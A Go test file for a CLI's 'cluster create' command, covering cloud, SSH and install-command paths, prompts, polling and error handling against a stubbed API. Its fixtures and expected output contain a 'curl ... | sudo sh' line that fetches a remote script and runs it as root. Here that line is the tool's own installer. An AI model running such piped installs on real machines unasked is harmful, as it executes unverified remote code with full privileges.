package cli

import (
	"context"
	"encoding/json"
	"errors"
	"io"
	"net/http"
	"os"
	"path/filepath"
	"reflect"
	"strings"
	"testing"
	"time"

	"github.com/coffeece/goship/internal/portal"
	"github.com/spf13/cobra"
)

func TestClusterCreateCloudSendsAccountRegionSize(t *testing.T) {
	var body map[string]any
	var gotMethod, gotPath string
	stubAPIWithOrg(t, func(w http.ResponseWriter, r *http.Request) {
		switch {
		case r.Method == http.MethodGet && r.URL.Path == "/api/v1/orgs/acme/cloud-accounts":
			w.Write([]byte(`[{"id":"acc-1","provider":"digitalocean","label":"acme-do"}]`)) //nolint:errcheck
		case r.Method == http.MethodPost && r.URL.Path == "/api/v1/orgs/acme/clusters":
			gotMethod, gotPath = r.Method, r.URL.Path
			json.NewDecoder(r.Body).Decode(&body)                              //nolint:errcheck
			w.Write([]byte(`{"id":"n1","name":"n1","status":"provisioning"}`)) //nolint:errcheck
		default:
			t.Errorf("unexpected request %s %s", r.Method, r.URL.Path)
		}
	})

	if _, err := run(t, "", "cluster", "create", "n1",
		"--cloud", "acme-do", "--region", "nyc3", "--size", "s-4vcpu-8gb", "--no-wait"); err != nil {
		t.Fatal(err)
	}
	if gotMethod != http.MethodPost || gotPath != "/api/v1/orgs/acme/clusters" {
		t.Fatalf("request = %s %s", gotMethod, gotPath)
	}
	if body["name"] != "n1" || body["cloud_account_id"] != "acc-1" || body["region"] != "nyc3" || body["size"] != "s-4vcpu-8gb" {
		t.Errorf("body = %v", body)
	}
}

func TestClusterCreateSSHSendsHostAndKey(t *testing.T) {
	keyFile := filepath.Join(t.TempDir(), "id_ed25519")
	if err := os.WriteFile(keyFile, []byte("fake-key-material"), 0o600); err != nil {
		t.Fatal(err)
	}

	var body map[string]any
	stubAPIWithOrg(t, func(w http.ResponseWriter, r *http.Request) {
		if r.Method != http.MethodPost {
			t.Errorf("unexpected request %s %s", r.Method, r.URL.Path)
			return
		}
		json.NewDecoder(r.Body).Decode(&body)                              //nolint:errcheck
		w.Write([]byte(`{"id":"n1","name":"n1","status":"provisioning"}`)) //nolint:errcheck
	})

	if _, err := run(t, "", "cluster", "create", "n1", "--host", "203.0.113.5", "--ssh-key", keyFile, "--no-wait"); err != nil {
		t.Fatal(err)
	}
	if body["type"] != "vps" || body["host"] != "203.0.113.5" || body["ssh_key"] != "fake-key-material" {
		t.Errorf("body = %v", body)
	}
}

func TestClusterCreateNeedsExactlyOnePath(t *testing.T) {
	stubAPIWithOrg(t, func(w http.ResponseWriter, r *http.Request) {
		t.Errorf("unexpected request %s %s", r.Method, r.URL.Path)
	})

	for _, args := range [][]string{
		{},
		{"--cloud", "acme-do", "--host", "203.0.113.5"},
		{"--host", "203.0.113.5", "--kubeconfig", "kc"},
		{"--cloud", "acme-do", "--kubeconfig", "kc"},
	} {
		_, err := run(t, "", append([]string{"cluster", "create", "n1"}, args...)...)
		if err == nil || err.Error() != "pass exactly one of --cloud, --host or --server" {
			t.Errorf("%v: got %v", args, err)
		}
	}
}

// Connecting a Kubernetes cluster is coming soon: the help offers only the
// ways that work.
func TestClusterCreateHelpOffersNoKubeconfig(t *testing.T) {
	for _, args := range [][]string{{"cluster", "create", "--help"}, {"cluster", "--help"}} {
		out, err := run(t, "", args...)
		if err != nil {
			t.Fatal(err)
		}
		if strings.Contains(strings.ToLower(out), "kubeconfig") || !strings.Contains(out, "--server") {
			t.Errorf("%v:\n%s", args, out)
		}
	}
}

// The installation refuses a host that is not an IP address once it issues
// the build service's certificate.
func TestClusterCreateHostHelpTakesAnIPv4Address(t *testing.T) {
	out, err := run(t, "", "cluster", "create", "--help")
	if err != nil {
		t.Fatal(err)
	}
	for l := range strings.SplitSeq(out, "\n") {
		if strings.Contains(l, "--host string") && !strings.HasSuffix(l, " the server's public IPv4 address") {
			t.Errorf("--host help: %q", l)
		}
	}
}

// The hidden --kubeconfig still reaches the API, whose refusal is printed as
// it wrote it.
func TestClusterCreateHiddenKubeconfigGetsTheAPIAnswer(t *testing.T) {
	kubeconfig := filepath.Join(t.TempDir(), "config")
	if err := os.WriteFile(kubeconfig, []byte("apiVersion: v1\nkind: Config\n"), 0o600); err != nil {
		t.Fatal(err)
	}

	const refusal = "connecting an existing Kubernetes cluster is coming soon: connect a server over SSH or create a cluster on a cloud account"
	var body map[string]any
	var gotPath string
	stubAPIWithOrg(t, func(w http.ResponseWriter, r *http.Request) {
		if r.Method != http.MethodPost {
			t.Errorf("unexpected request %s %s", r.Method, r.URL.Path)
			return
		}
		gotPath = r.URL.Path
		json.NewDecoder(r.Body).Decode(&body) //nolint:errcheck
		w.WriteHeader(http.StatusBadRequest)
		w.Write([]byte(`{"error":"` + refusal + `","code":"invalid_request"}`)) //nolint:errcheck
	})

	_, err := run(t, "", "cluster", "create", "k1", "--kubeconfig", kubeconfig, "--no-wait")
	if err == nil || err.Error() != refusal {
		t.Fatalf("err = %v", err)
	}
	if gotPath != "/api/v1/orgs/acme/clusters" || body["type"] != "kubernetes" || body["kubeconfig"] != "apiVersion: v1\nkind: Config\n" {
		t.Errorf("request = %s %v", gotPath, body)
	}
	if _, ok := body["ssh_key"]; ok {
		t.Errorf("a kubeconfig cluster sends no SSH fields: %v", body)
	}
}

func TestClusterCreateMissingSizeWithoutTTYErrors(t *testing.T) {
	orig := stdinIsTTY
	stdinIsTTY = func(*cobra.Command) bool { return false }
	t.Cleanup(func() { stdinIsTTY = orig })

	stubAPIWithOrg(t, func(w http.ResponseWriter, r *http.Request) {
		w.Write([]byte(`[{"id":"acc-1","provider":"digitalocean","label":"acme-do"}]`)) //nolint:errcheck
	})

	_, err := run(t, "", "cluster", "create", "n1", "--cloud", "acme-do", "--region", "nyc3")
	if err == nil || !strings.Contains(err.Error(), "--size") {
		t.Fatalf("got %v", err)
	}
}

// runWithStderr is run with a context and a stdin of the test's choosing,
// handing back stderr too — where prompts and follow notes go.
func runWithStderr(t *testing.T, ctx context.Context, in io.Reader, args ...string) (stdout, stderr string, err error) {
	t.Helper()
	var out, errOut strings.Builder
	root := NewRoot("test")
	root.SetArgs(args)
	root.SetOut(&out)
	root.SetErr(&errOut)
	root.SetIn(in)

	err = root.ExecuteContext(ctx)
	return out.String(), errOut.String(), err
}

func TestClusterCreatePromptsForRegionAndSizeOnTTY(t *testing.T) {
	orig := stdinIsTTY
	stdinIsTTY = func(*cobra.Command) bool { return true }
	t.Cleanup(func() { stdinIsTTY = orig })

	var body map[string]any
	stubAPIWithOrg(t, func(w http.ResponseWriter, r *http.Request) {
		switch {
		case r.Method == http.MethodGet && r.URL.Path == "/api/v1/orgs/acme/cloud-accounts":
			w.Write([]byte(`[{"id":"acc-1","provider":"digitalocean","label":"acme-do"}]`)) //nolint:errcheck
		case r.Method == http.MethodGet && r.URL.Path == "/api/v1/orgs/acme/cloud-accounts/acc-1/regions":
			w.Write([]byte(`[{"slug":"nyc1","label":"New York 1","country":"US"},{"slug":"nyc3","label":"New York 3","country":"US"}]`)) //nolint:errcheck
		case r.Method == http.MethodGet && r.URL.Path == "/api/v1/orgs/acme/cloud-accounts/acc-1/sizes":
			w.Write([]byte(`[{"slug":"s-1vcpu-1gb","vcpu":1,"memory_mb":1024,"disk_gb":25,"price_monthly":48,"currency":"USD","band":{"slug":"b1","price_cents":9900,"currency":"brl"}},` +
				`{"slug":"s-2vcpu-4gb","vcpu":2,"memory_mb":4096,"disk_gb":80}]`)) //nolint:errcheck
		case r.Method == http.MethodPost && r.URL.Path == "/api/v1/orgs/acme/clusters":
			json.NewDecoder(r.Body).Decode(&body)                              //nolint:errcheck
			w.Write([]byte(`{"id":"n1","name":"n1","status":"provisioning"}`)) //nolint:errcheck
		default:
			t.Errorf("unexpected request %s %s", r.Method, r.URL.Path)
		}
	})

	_, stderr, err := runWithStderr(t, context.Background(), strings.NewReader("2\n1\n"), "cluster", "create", "n1", "--cloud", "acme-do", "--no-wait")
	if err != nil {
		t.Fatal(err)
	}
	if body["region"] != "nyc3" {
		t.Errorf("region = %v, want the second in the list (nyc3)", body["region"])
	}
	if body["size"] != "s-1vcpu-1gb" {
		t.Errorf("size = %v, want the first in the list (s-1vcpu-1gb)", body["size"])
	}
	if !strings.Contains(stderr, "s-1vcpu-1gb — 1 vCPU, 1 GB RAM, 25 GB disk, US$ 48/mo (GoShip R$ 99,00/mo)") {
		t.Errorf("priced size line missing from the prompt:\n%s", stderr)
	}
	if !strings.Contains(stderr, "s-2vcpu-4gb — 2 vCPU, 4 GB RAM, 80 GB disk\n") {
		t.Errorf("unpriced size should end at its disk:\n%s", stderr)
	}
	if strings.Contains(stderr, "/mo/mo") || strings.Contains(stderr, "-/mo") {
		t.Errorf("prompt doubles or dangles the /mo suffix:\n%s", stderr)
	}
}

// Regression: stdin used to be wrapped in a bufio.Reader before the TTY check,
// which then never saw an *os.File and refused to prompt on a real terminal.
func TestClusterCreateChecksTTYBeforeWrappingStdin(t *testing.T) {
	in := strings.NewReader("1\n1\n")
	orig := stdinIsTTY
	calls := 0
	stdinIsTTY = func(cmd *cobra.Command) bool {
		calls++
		if got := cmd.InOrStdin(); got != io.Reader(in) {
			t.Errorf("stdinIsTTY saw %T, want the reader the command was given", got)
		}
		return true
	}
	t.Cleanup(func() { stdinIsTTY = orig })

	stubAPIWithOrg(t, func(w http.ResponseWriter, r *http.Request) {
		switch {
		case r.Method == http.MethodGet && r.URL.Path == "/api/v1/orgs/acme/cloud-accounts":
			w.Write([]byte(`[{"id":"acc-1","provider":"digitalocean","label":"acme-do"}]`)) //nolint:errcheck
		case r.Method == http.MethodGet && r.URL.Path == "/api/v1/orgs/acme/cloud-accounts/acc-1/regions":
			w.Write([]byte(`[{"slug":"nyc3","label":"New York 3","country":"US"}]`)) //nolint:errcheck
		case r.Method == http.MethodGet && r.URL.Path == "/api/v1/orgs/acme/cloud-accounts/acc-1/sizes":
			w.Write([]byte(`[{"slug":"s-1vcpu-1gb","vcpu":1,"memory_mb":1024,"disk_gb":25}]`)) //nolint:errcheck
		case r.Method == http.MethodPost && r.URL.Path == "/api/v1/orgs/acme/clusters":
			w.Write([]byte(`{"id":"n1","name":"n1","status":"provisioning"}`)) //nolint:errcheck
		default:
			t.Errorf("unexpected request %s %s", r.Method, r.URL.Path)
		}
	})

	if _, _, err := runWithStderr(t, context.Background(), in, "cluster", "create", "n1", "--cloud", "acme-do", "--no-wait"); err != nil {
		t.Fatal(err)
	}
	if calls == 0 {
		t.Error("stdinIsTTY was never asked")
	}
}

func TestClusterCreateRejectsFlagsOfTheOtherPath(t *testing.T) {
	stubAPIWithOrg(t, func(w http.ResponseWriter, r *http.Request) {
		t.Errorf("unexpected request %s %s", r.Method, r.URL.Path)
	})

	for _, tc := range []struct {
		args []string
		want string
	}{
		{[]string{"--host", "203.0.113.5", "--ssh-key", "k", "--region", "nyc3"}, "--region only applies with --cloud"},
		{[]string{"--host", "203.0.113.5", "--ssh-key", "k", "--size", "s"}, "--size only applies with --cloud"},
		{[]string{"--cloud", "acme-do", "--port", "2222"}, "--port only applies with --host"},
		{[]string{"--cloud", "acme-do", "--ssh-user", "ubuntu"}, "--ssh-user only applies with --host"},
		{[]string{"--cloud", "acme-do", "--ssh-key", "k"}, "--ssh-key only applies with --host"},
		{[]string{"--kubeconfig", "kc", "--region", "nyc3"}, "--region only applies with --cloud"},
		{[]string{"--kubeconfig", "kc", "--port", "2222"}, "--port only applies with --host"},
	} {
		_, err := run(t, "", append([]string{"cluster", "create", "n1"}, tc.args...)...)
		if err == nil || !strings.Contains(err.Error(), tc.want) {
			t.Errorf("%v: got %v, want %q", tc.args, err, tc.want)
		}
	}
}

func TestClusterCreateNoWaitPointsAtClusters(t *testing.T) {
	stubAPIWithOrg(t, func(w http.ResponseWriter, r *http.Request) {
		switch {
		case r.Method == http.MethodGet && r.URL.Path == "/api/v1/orgs/acme/cloud-accounts":
			w.Write([]byte(`[{"id":"acc-1","provider":"digitalocean","label":"acme-do"}]`)) //nolint:errcheck
		case r.Method == http.MethodPost && r.URL.Path == "/api/v1/orgs/acme/clusters":
			w.Write([]byte(`{"id":"n1","name":"n1","status":"provisioning"}`)) //nolint:errcheck
		default:
			t.Errorf("unexpected request %s %s", r.Method, r.URL.Path)
		}
	})

	out, err := run(t, "", "cluster", "create", "n1", "--cloud", "acme-do", "--region", "nyc3", "--size", "s", "--no-wait")
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(out, "`goship clusters`") {
		t.Errorf("output = %q", out)
	}
}

// followAPI answers the create-and-follow calls of `cluster create --cloud`,
// handing each poll of the cluster to poll.
func followAPI(t *testing.T, poll http.HandlerFunc) {
	t.Helper()
	origInterval := clusterPollInterval
	clusterPollInterval = time.Millisecond
	t.Cleanup(func() { clusterPollInterval = origInterval })

	stubAPIWithOrg(t, func(w http.ResponseWriter, r *http.Request) {
		switch {
		case r.URL.Path == "/api/v1/orgs/acme/projects":
			w.Write([]byte(`[{"slug":"atlas"}]`)) //nolint:errcheck
		case r.Method == http.MethodGet && r.URL.Path == "/api/v1/orgs/acme/cloud-accounts":
			w.Write([]byte(`[{"id":"acc-1","provider":"digitalocean","label":"acme-do"}]`)) //nolint:errcheck
		case r.Method == http.MethodPost && r.URL.Path == "/api/v1/orgs/acme/clusters":
			w.Write([]byte(`{"id":"n1","name":"n1","status":"provisioning","stage":"creating_machine"}`)) //nolint:errcheck
		case r.Method == http.MethodGet && r.URL.Path == "/api/v1/orgs/acme/clusters/n1":
			poll(w, r)
		default:
			t.Errorf("unexpected request %s %s", r.Method, r.URL.Path)
		}
	})
}

var followArgs = []string{"cluster", "create", "n1", "--cloud", "acme-do", "--region", "nyc3", "--size", "s-1vcpu-1gb"}

func TestClusterCreateFollowRidesOutTransientErrors(t *testing.T) {
	polls := 0
	followAPI(t, func(w http.ResponseWriter, _ *http.Request) {
		polls++
		if polls <= 2 {
			w.WriteHeader(http.StatusBadGateway)
			return
		}
		w.Write([]byte(`{"id":"n1","name":"n1","status":"active"}`)) //nolint:errcheck
	})

	out, stderr, err := runWithStderr(t, context.Background(), strings.NewReader(""), followArgs...)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(out, "ready") {
		t.Errorf("output = %q", out)
	}
	if strings.Count(stderr, "retrying") != 2 {
		t.Errorf("want one retry note per 502, stderr = %q", stderr)
	}
}

func TestClusterCreateFollowGivesUpAfterRepeatedErrors(t *testing.T) {
	polls := 0
	followAPI(t, func(w http.ResponseWriter, _ *http.Request) {
		polls++
		w.WriteHeader(http.StatusBadGateway)
	})

	_, _, err := runWithStderr(t, context.Background(), strings.NewReader(""), followArgs...)
	if err == nil {
		t.Fatal("expected an error after repeated 502s")
	}
	if polls != maxPollRetries+1 {
		t.Errorf("polls = %d, want %d", polls, maxPollRetries+1)
	}
}

func TestClusterCreateFollowStopsAtOnceOnClientError(t *testing.T) {
	polls := 0
	followAPI(t, func(w http.ResponseWriter, _ *http.Request) {
		polls++
		w.WriteHeader(http.StatusNotFound)
		w.Write([]byte(`{"error":"cluster not found"}`)) //nolint:errcheck
	})

	_, _, err := runWithStderr(t, context.Background(), strings.NewReader(""), followArgs...)
	if err == nil || !strings.Contains(err.Error(), "cluster not found") {
		t.Fatalf("got %v", err)
	}
	if polls != 1 {
		t.Errorf("polls = %d, want a 404 to end the follow at once", polls)
	}
}

func TestClusterCreateFollowTimesOut(t *testing.T) {
	followAPI(t, func(w http.ResponseWriter, _ *http.Request) {
		w.Write([]byte(`{"id":"n1","name":"n1","status":"provisioning","stage":"installing_k3s"}`)) //nolint:errcheck
	})

	_, _, err := runWithStderr(t, context.Background(), strings.NewReader(""), append(followArgs, "--timeout", "20ms")...)
	if err == nil || !strings.Contains(err.Error(), "--timeout") || !strings.Contains(err.Error(), "goship cluster info n1") {
		t.Fatalf("got %v", err)
	}
}

// Ctrl-C ends the follow, not the cluster: nothing failed, so it exits 0.
func TestClusterCreateInterruptedFollowIsNotAFailure(t *testing.T) {
	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()
	followAPI(t, func(w http.ResponseWriter, _ *http.Request) {
		cancel()
		w.Write([]byte(`{"id":"n1","name":"n1","status":"provisioning","stage":"installing_k3s"}`)) //nolint:errcheck
	})

	out, stderr, err := runWithStderr(t, ctx, strings.NewReader(""), followArgs...)
	if err != nil {
		t.Fatalf("got %v, want a clean exit", err)
	}
	if !strings.Contains(stderr, "Stopped following; the cluster keeps provisioning — run `goship cluster info n1`") {
		t.Errorf("stderr = %q", stderr)
	}
	if strings.Contains(out, "✗") {
		t.Errorf("a stopped follow must not mark a step failed: %q", out)
	}
}

func TestClusterCreateFollowFailureWithoutStageOrReason(t *testing.T) {
	followAPI(t, func(w http.ResponseWriter, _ *http.Request) {
		w.Write([]byte(`{"id":"n1","name":"n1","status":"error","stage":""}`)) //nolint:errcheck
	})

	out, _, err := runWithStderr(t, context.Background(), strings.NewReader(""), followArgs...)
	if err == nil || err.Error() != "cluster n1 failed" {
		t.Fatalf("got %v, want exactly %q", err, "cluster n1 failed")
	}
	if strings.Contains(out, "\n\n") {
		t.Errorf("an empty reason should not print a blank line: %q", out)
	}
}

func TestClusterCreateFollowsUntilActive(t *testing.T) {
	origInterval := clusterPollInterval
	clusterPollInterval = time.Millisecond
	t.Cleanup(func() { clusterPollInterval = origInterval })

	polls := 0
	stubAPIWithOrg(t, func(w http.ResponseWriter, r *http.Request) {
		switch {
		case r.Method == http.MethodGet && r.URL.Path == "/api/v1/orgs/acme/cloud-accounts":
			w.Write([]byte(`[{"id":"acc-1","provider":"digitalocean","label":"acme-do"}]`)) //nolint:errcheck
		case r.Method == http.MethodPost && r.URL.Path == "/api/v1/orgs/acme/clusters":
			w.Write([]byte(`{"id":"n1","name":"n1","status":"provisioning","stage":"creating_machine"}`)) //nolint:errcheck
		case r.Method == http.MethodGet && r.URL.Path == "/api/v1/orgs/acme/clusters/n1":
			polls++
			if polls == 1 {
				w.Write([]byte(`{"id":"n1","name":"n1","status":"provisioning","stage":"installing_k3s"}`)) //nolint:errcheck
				return
			}
			w.Write([]byte(`{"id":"n1","name":"n1","status":"active","stage":""}`)) //nolint:errcheck
		default:
			t.Errorf("unexpected request %s %s", r.Method, r.URL.Path)
		}
	})

	out, err := run(t, "", "cluster", "create", "n1", "--cloud", "acme-do", "--region", "nyc3", "--size", "s-1vcpu-1gb")
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(out, "Installing Kubernetes") {
		t.Errorf("output should show the stage title: %q", out)
	}
	if !strings.Contains(out, "✓") {
		t.Errorf("output should show a completed step: %q", out)
	}
	if !strings.Contains(out, "ready") {
		t.Errorf("output should say the cluster is ready: %q", out)
	}
}

func TestClusterCreateFollowStopsOnError(t *testing.T) {
	origInterval := clusterPollInterval
	clusterPollInterval = time.Millisecond
	t.Cleanup(func() { clusterPollInterval = origInterval })

	stubAPIWithOrg(t, func(w http.ResponseWriter, r *http.Request) {
		switch {
		case r.Method == http.MethodGet && r.URL.Path == "/api/v1/orgs/acme/cloud-accounts":
			w.Write([]byte(`[{"id":"acc-1","provider":"digitalocean","label":"acme-do"}]`)) //nolint:errcheck
		case r.Method == http.MethodPost && r.URL.Path == "/api/v1/orgs/acme/clusters":
			w.Write([]byte(`{"id":"n1","name":"n1","status":"provisioning","stage":"waiting_ssh"}`)) //nolint:errcheck
		case r.Method == http.MethodGet && r.URL.Path == "/api/v1/orgs/acme/clusters/n1":
			w.Write([]byte(`{"id":"n1","name":"n1","status":"error","stage":"waiting_ssh","error_message":"ssh never answered"}`)) //nolint:errcheck
		default:
			t.Errorf("unexpected request %s %s", r.Method, r.URL.Path)
		}
	})

	out, err := run(t, "", "cluster", "create", "n1", "--cloud", "acme-do", "--region", "nyc3", "--size", "s-1vcpu-1gb")
	if err == nil || !strings.Contains(err.Error(), "ssh never answered") {
		t.Fatalf("got %v", err)
	}
	if !strings.Contains(out, "Waiting for SSH") {
		t.Errorf("output should show the stage title: %q", out)
	}
	if !strings.Contains(out, "ssh never answered") {
		t.Errorf("output should show the error message: %q", out)
	}
}

func TestClusterCreateJSONSkipsFollow(t *testing.T) {
	gets := 0
	stubAPIWithOrg(t, func(w http.ResponseWriter, r *http.Request) {
		switch {
		case r.Method == http.MethodGet && r.URL.Path == "/api/v1/orgs/acme/cloud-accounts":
			w.Write([]byte(`[{"id":"acc-1","provider":"digitalocean","label":"acme-do"}]`)) //nolint:errcheck
		case r.Method == http.MethodPost && r.URL.Path == "/api/v1/orgs/acme/clusters":
			w.Write([]byte(`{"id":"n1","name":"n1","status":"provisioning"}`)) //nolint:errcheck
		case r.Method == http.MethodGet && r.URL.Path == "/api/v1/orgs/acme/clusters/n1":
			gets++
			w.Write([]byte(`{"id":"n1","name":"n1","status":"active"}`)) //nolint:errcheck
		default:
			t.Errorf("unexpected request %s %s", r.Method, r.URL.Path)
		}
	})

	out, err := run(t, "", "cluster", "create", "n1",
		"--cloud", "acme-do", "--region", "nyc3", "--size", "s-1vcpu-1gb", "-o", "json")
	if err != nil {
		t.Fatal(err)
	}
	if gets != 0 {
		t.Errorf("json output should not poll the cluster, got %d GETs", gets)
	}
	if !strings.Contains(out, `"id"`) {
		t.Errorf("output should be the created cluster's JSON: %q", out)
	}
}

func TestClusterCreateSendsEnvironments(t *testing.T) {
	var raw string
	stubAPIWithOrg(t, func(w http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(r.Body)
		raw = string(b)
		w.Write([]byte(`{"id":"n1","name":"n1","status":"provisioning","environments":["development","production"]}`)) //nolint:errcheck
	})

	keyFile := filepath.Join(t.TempDir(), "id_ed25519")
	if err := os.WriteFile(keyFile, []byte("k"), 0o600); err != nil {
		t.Fatal(err)
	}
	out, err := run(t, "", "cluster", "create", "n1", "--host", "203.0.113.5", "--ssh-key", keyFile,
		"--environment", "development", "--environment", "production", "--no-wait")
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(raw, `"environments":["development","production"]`) {
		t.Errorf("body = %s", raw)
	}
	if !strings.Contains(out, "Environments development, production run on it once it is active.") {
		t.Errorf("output = %q", out)
	}
}

func TestClusterCreateOmitsEnvironmentsByDefault(t *testing.T) {
	var raw string
	stubAPIWithOrg(t, func(w http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(r.Body)
		raw = string(b)
		w.Write([]byte(`{"id":"n1","name":"n1","status":"provisioning"}`)) //nolint:errcheck
	})

	keyFile := filepath.Join(t.TempDir(), "id_ed25519")
	if err := os.WriteFile(keyFile, []byte("k"), 0o600); err != nil {
		t.Fatal(err)
	}
	if _, err := run(t, "", "cluster", "create", "n1", "--host", "203.0.113.5", "--ssh-key", keyFile, "--no-wait"); err != nil {
		t.Fatal(err)
	}
	if strings.Contains(raw, "environments") {
		t.Errorf("body = %s", raw)
	}
}

// Without --environment the request leaves the choice to the API, and the
// output reports what the API pointed, not what the flag said.
func TestClusterCreateReportsWhatTheAPIPointed(t *testing.T) {
	keyFile := filepath.Join(t.TempDir(), "id_ed25519")
	if err := os.WriteFile(keyFile, []byte("fake-key-material"), 0o600); err != nil {
		t.Fatal(err)
	}

	var body map[string]any
	stubAPIWithOrg(t, func(w http.ResponseWriter, r *http.Request) {
		if r.Method != http.MethodPost || r.URL.Path != "/api/v1/orgs/acme/clusters" {
			t.Errorf("unexpected request %s %s", r.Method, r.URL.Path)
			return
		}
		json.NewDecoder(r.Body).Decode(&body) //nolint:errcheck
		w.WriteHeader(http.StatusCreated)
		w.Write([]byte(`{"id":"n1","name":"n1","status":"provisioning","environments":["development","staging"],` + //nolint:errcheck
			`"environments_not_pointed":[{"environment":"production","error":"it still holds apps on another cluster"}]}`))
	})

	out, err := run(t, "", "cluster", "create", "n1", "--host", "203.0.113.5", "--ssh-key", keyFile, "--no-wait")
	if err != nil {
		t.Fatal(err)
	}
	if _, ok := body["environments"]; ok {
		t.Errorf("body = %v, want no environments key without --environment", body)
	}
	if !strings.Contains(out, "Environments development, staging run on it once it is active.\n") {
		t.Errorf("output = %q, want the environments the API pointed", out)
	}
	dashboard := os.Getenv("GOSHIP_API")
	want := "Environment production could not be pointed at it: it still holds apps on another cluster. Point it from " + dashboard + "/orgs/acme/environments.\n"
	if !strings.Contains(out, want) {
		t.Errorf("output = %q, want %q", out, want)
	}
}

// serverInstall is the install a cluster added with --server carries while
// its command is valid.
const serverInstall = `{"command":"curl -fsSL https://goship.sh/install/abc123 | sudo sh","url":"https://goship.sh/install/abc123",` +
	`"expires_at":"2026-12-17T15:04:00Z","goship_address":"198.51.100.7","ports":[` +
	`{"port":22,"from":"198.51.100.7","purpose":"SSH (or the port your server's SSH uses)"},` +
	`{"port":6443,"from":"198.51.100.7","purpose":"Kubernetes API"},` +
	`{"port":20443,"from":"198.51.100.7","purpose":"builds"},` +
	`{"port":20500,"from":"198.51.100.7","purpose":"image registry"},` +
	`{"port":80,"from":"anywhere","purpose":"apps"},{"port":443,"from":"anywhere","purpose":"apps"}]}`

const serverBlock = "Run this on your server:\n\n" +
	"  curl -fsSL https://goship.sh/install/abc123 | sudo sh\n\n" +
	"Valid until 15:04 UTC, for one server.\n" +
	"Open at your provider's firewall: 22, 6443, 20443 and 20500 to 198.51.100.7; 80 and 443 to everyone.\n" +
	"If your server's public address is not the one it reaches the internet from: curl -fsSL https://goship.sh/install/abc123 | sudo sh -s -- --ip <address>\n"

const waitingCluster = `{"id":"c1","name":"prod-1","status":"pending","stage":"waiting_server","by_command":true,"install":` + serverInstall + `}`

// fixClock makes now the time the commands see.
func fixClock(t *testing.T, at time.Time) {
	t.Helper()
	orig := clock
	clock = func() time.Time { return at }
	t.Cleanup(func() { clock = orig })
}

// serverAPI answers `cluster create prod-1 --server`, recording the body it
// was sent and handing each poll of the cluster to poll.
func serverAPI(t *testing.T, body *string, poll http.HandlerFunc) {
	t.Helper()
	origInterval := clusterPollInterval
	clusterPollInterval = time.Millisecond
	t.Cleanup(func() { clusterPollInterval = origInterval })
	fixClock(t, time.Date(2026, 12, 17, 10, 0, 0, 0, time.UTC))

	stubAPIWithOrg(t, func(w http.ResponseWriter, r *http.Request) {
		switch {
		case r.Method == http.MethodPost && r.URL.Path == "/api/v1/orgs/acme/clusters":
			b, _ := io.ReadAll(r.Body)
			*body = string(b)
			w.WriteHeader(http.StatusCreated)
			w.Write([]byte(waitingCluster)) //nolint:errcheck
		case r.Method == http.MethodGet && r.URL.Path == "/api/v1/orgs/acme/clusters/c1" && poll != nil:
			poll(w, r)
		default:
			t.Errorf("unexpected request %s %s", r.Method, r.URL.Path)
		}
	})
}

func TestCreateWithServerPrintsTheCommandAndFollows(t *testing.T) {
	stages := []string{
		`{"id":"c1","name":"prod-1","status":"pending","stage":"waiting_server"}`,
		`{"id":"c1","name":"prod-1","status":"pending","stage":"checking_server"}`,
		`{"id":"c1","name":"prod-1","status":"provisioning","stage":"checking_server"}`,
		`{"id":"c1","name":"prod-1","status":"provisioning","stage":"installing_k3s"}`,
		`{"id":"c1","name":"prod-1","status":"provisioning","stage":"installing_build"}`,
		`{"id":"c1","name":"prod-1","status":"provisioning","stage":"testing_ports"}`,
		`{"id":"c1","name":"prod-1","status":"provisioning","stage":"registering"}`,
		`{"id":"c1","name":"prod-1","status":"provisioning","stage":"measuring"}`,
		`{"id":"c1","name":"prod-1","status":"active","stage":""}`,
	}
	polls := 0
	var body string
	serverAPI(t, &body, func(w http.ResponseWriter, _ *http.Request) {
		w.Write([]byte(stages[min(polls, len(stages)-1)])) //nolint:errcheck
		polls++
	})

	out, err := run(t, "", "cluster", "create", "prod-1", "--server")
	if err != nil {
		t.Fatal(err)
	}
	if body != `{"name":"prod-1","server":true}` {
		t.Errorf("body = %s", body)
	}
	last := -1
	for _, want := range []string{serverBlock, "Waiting for your server", "Checking the server", "Installing Kubernetes",
		"Installing the build service", "Testing the connection", "Registering with GoShip", "Measuring capacity", "Cluster prod-1 is ready."} {
		i := strings.Index(out, want)
		if i <= last {
			t.Fatalf("%q missing or out of order:\n%s", want, out)
		}
		last = i
	}
	if !strings.Contains(out, "--ip <address>\n\n→ Waiting for your server\n") {
		t.Errorf("want one blank line between the command and the stages:\n%q", out)
	}
	if strings.Contains(out, "Follow it:") {
		t.Errorf("the follow points at following it:\n%s", out)
	}
	if strings.Count(out, "Checking the server") != 2 {
		t.Errorf("checking_server should be one step, begun once and done once:\n%s", out)
	}
}

func TestCreateWithServerNoWait(t *testing.T) {
	var body string
	serverAPI(t, &body, nil)

	out, err := run(t, "", "cluster", "create", "prod-1", "--server", "--no-wait")
	if err != nil {
		t.Fatal(err)
	}
	if want := serverBlock + "Follow it: goship cluster info prod-1\n"; !strings.HasSuffix(out, want) {
		t.Errorf("output = %q, want it to end with %q", out, want)
	}
}

func TestCreateWithServerAsJSON(t *testing.T) {
	var body string
	serverAPI(t, &body, nil)

	out, err := run(t, "", "cluster", "create", "prod-1", "--server", "-o", "json")
	if err != nil {
		t.Fatal(err)
	}
	var got map[string]any
	if err := json.Unmarshal([]byte(out), &got); err != nil {
		t.Fatalf("%v: %q", err, out)
	}
	install, _ := got["install"].(map[string]any)
	if install["command"] != "curl -fsSL https://goship.sh/install/abc123 | sudo sh" || install["url"] != "https://goship.sh/install/abc123" {
		t.Errorf("output = %s", out)
	}
}

func TestCreatePathsAreExclusive(t *testing.T) {
	stubAPIWithOrg(t, func(w http.ResponseWriter, r *http.Request) {
		t.Errorf("unexpected request %s %s", r.Method, r.URL.Path)
	})

	for _, args := range [][]string{
		{"--server", "--host", "203.0.113.10"},
		{"--server", "--cloud", "acme-do"},
		{},
	} {
		_, err := run(t, "", append([]string{"cluster", "create", "prod-1"}, args...)...)
		if err == nil || err.Error() != "pass exactly one of --cloud, --host or --server" {
			t.Errorf("%v: got %v", args, err)
		}
	}
}

func TestServerRefusesSSHFlags(t *testing.T) {
